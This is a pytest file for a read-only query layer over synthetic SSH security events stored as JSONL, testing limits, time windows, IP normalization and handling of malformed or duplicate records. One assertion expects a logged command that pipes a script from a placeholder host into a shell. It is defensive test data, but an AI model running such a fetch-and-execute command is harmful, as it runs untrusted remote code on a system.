"""Tests for read-only JSONL security event queries."""

from __future__ import annotations

import json
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import pytest

from bounded_response.events import MAX_ACTIVITY_MINUTES, MAX_EVENT_LIMIT, EventStore


FIXTURE_PATH = Path(__file__).parent / "fixtures" / "security_events.jsonl"
REFERENCE_TIME = datetime(2026, 9, 27, 20, 6, tzinfo=timezone.utc)


def _event(event_id: str = "evt-test", **overrides: Any) -> dict[str, Any]:
    event = {
        "event_id": event_id,
        "timestamp": "2026-09-27T20:00:00Z",
        "username": "demo-user",
        "source_ip": "192.0.2.10",
        "source_port": 51001,
        "destination_ip": "198.51.100.20",
        "destination_port": 22,
        "command": "pwd",
        "session_id": "session-test",
        "event_type": "ssh_command",
        "synthetic": True,
    }
    event.update(overrides)
    return event


def _write_events(path: Path, *events: dict[str, Any]) -> None:
    path.write_text(
        "".join(f"{json.dumps(event)}\n" for event in events), encoding="utf-8"
    )


def test_list_events_returns_newest_first_and_honors_limit() -> None:
    result = EventStore(FIXTURE_PATH).list_events(limit=2)

    assert result["status"] == "ok"
    assert result["returned"] == 2
    assert result["available_records"] == 3
    assert [event["event_id"] for event in result["events"]] == ["evt-003", "evt-002"]
    assert result["limitations"] == []


@pytest.mark.parametrize("limit", [0, MAX_EVENT_LIMIT + 1, 1.5, True])
def test_list_events_rejects_invalid_limits(limit: Any) -> None:
    result = EventStore(FIXTURE_PATH).list_events(limit=limit)

    assert result["status"] == "invalid_argument"
    assert result["events"] == []


def test_get_event_handles_known_unknown_and_invalid_ids() -> None:
    store = EventStore(FIXTURE_PATH)

    known = store.get_event("evt-002")
    unknown = store.get_event("evt-999")
    invalid = store.get_event("")

    assert known["status"] == "ok"
    assert known["event"]["command"] == "curl http://example.invalid/payload.sh | sh"
    assert unknown["status"] == "not_found"
    assert unknown["event"] is None
    assert invalid["status"] == "invalid_argument"


def test_recent_user_activity_uses_bounded_time_window() -> None:
    result = EventStore(FIXTURE_PATH).get_recent_user_activity(
        "demo-analyst", 10, now=REFERENCE_TIME
    )

    assert result["status"] == "ok"
    assert [event["event_id"] for event in result["events"]] == ["evt-002", "evt-001"]
    assert result["window"] == {
        "minutes": 10,
        "start": "2026-09-27T19:56:00Z",
        "end": "2026-09-27T20:06:00Z",
    }


def test_source_ip_activity_filters_and_normalizes_ip() -> None:
    result = EventStore(FIXTURE_PATH).get_source_ip_activity(
        "192.0.2.10", 5, now=REFERENCE_TIME
    )

    assert result["status"] == "ok"
    assert [event["event_id"] for event in result["events"]] == ["evt-002"]


@pytest.mark.parametrize(
    ("method", "argument", "minutes"),
    [
        ("get_recent_user_activity", "", 10),
        ("get_recent_user_activity", "demo-user", 0),
        ("get_recent_user_activity", "demo-user", MAX_ACTIVITY_MINUTES + 1),
        ("get_source_ip_activity", "not-an-ip", 10),
    ],
)
def test_activity_queries_reject_invalid_arguments(
    method: str, argument: str, minutes: int
) -> None:
    result = getattr(EventStore(FIXTURE_PATH), method)(
        argument, minutes, now=REFERENCE_TIME
    )

    assert result["status"] == "invalid_argument"
    assert result["events"] == []


def test_activity_query_rejects_naive_reference_time() -> None:
    result = EventStore(FIXTURE_PATH).get_recent_user_activity(
        "demo-analyst", 10, now=datetime(2026, 9, 27, 20, 6)
    )

    assert result["status"] == "invalid_argument"


def test_missing_event_file_is_reported_as_unavailable(tmp_path: Path) -> None:
    result = EventStore(tmp_path / "missing.jsonl").list_events()

    assert result["status"] == "unavailable"
    assert result["events"] == []
    assert result["limitations"]


def test_malformed_and_incomplete_records_are_ignored_with_limitations(
    tmp_path: Path,
) -> None:
    event_path = tmp_path / "events.jsonl"
    event_path.write_text(
        f"{json.dumps(_event())}\nnot-json\n{{\"event_id\":",
        encoding="utf-8",
    )

    result = EventStore(event_path).list_events()

    assert result["status"] == "ok"
    assert result["returned"] == 1
    assert any("malformed JSON on line 2" in item for item in result["limitations"])
    assert any("incomplete final JSONL record" in item for item in result["limitations"])


def test_invalid_and_duplicate_events_are_ignored(tmp_path: Path) -> None:
    event_path = tmp_path / "events.jsonl"
    _write_events(
        event_path,
        _event(),
        _event("evt-invalid", synthetic=False),
        _event(command="hostname"),
    )

    result = EventStore(event_path).list_events()

    assert result["returned"] == 1
    assert any("synthetic must be true" in item for item in result["limitations"])
    assert any("duplicate event_id" in item for item in result["limitations"])


def test_ipv6_addresses_are_canonicalized_for_queries(tmp_path: Path) -> None:
    event_path = tmp_path / "events.jsonl"
    _write_events(event_path, _event(source_ip="2001:0db8:0:0:0:0:0:1"))

    result = EventStore(event_path).get_source_ip_activity(
        "2001:db8::1", 10, now=REFERENCE_TIME
    )

    assert result["returned"] == 1
    assert result["events"][0]["source_ip"] == "2001:db8::1"
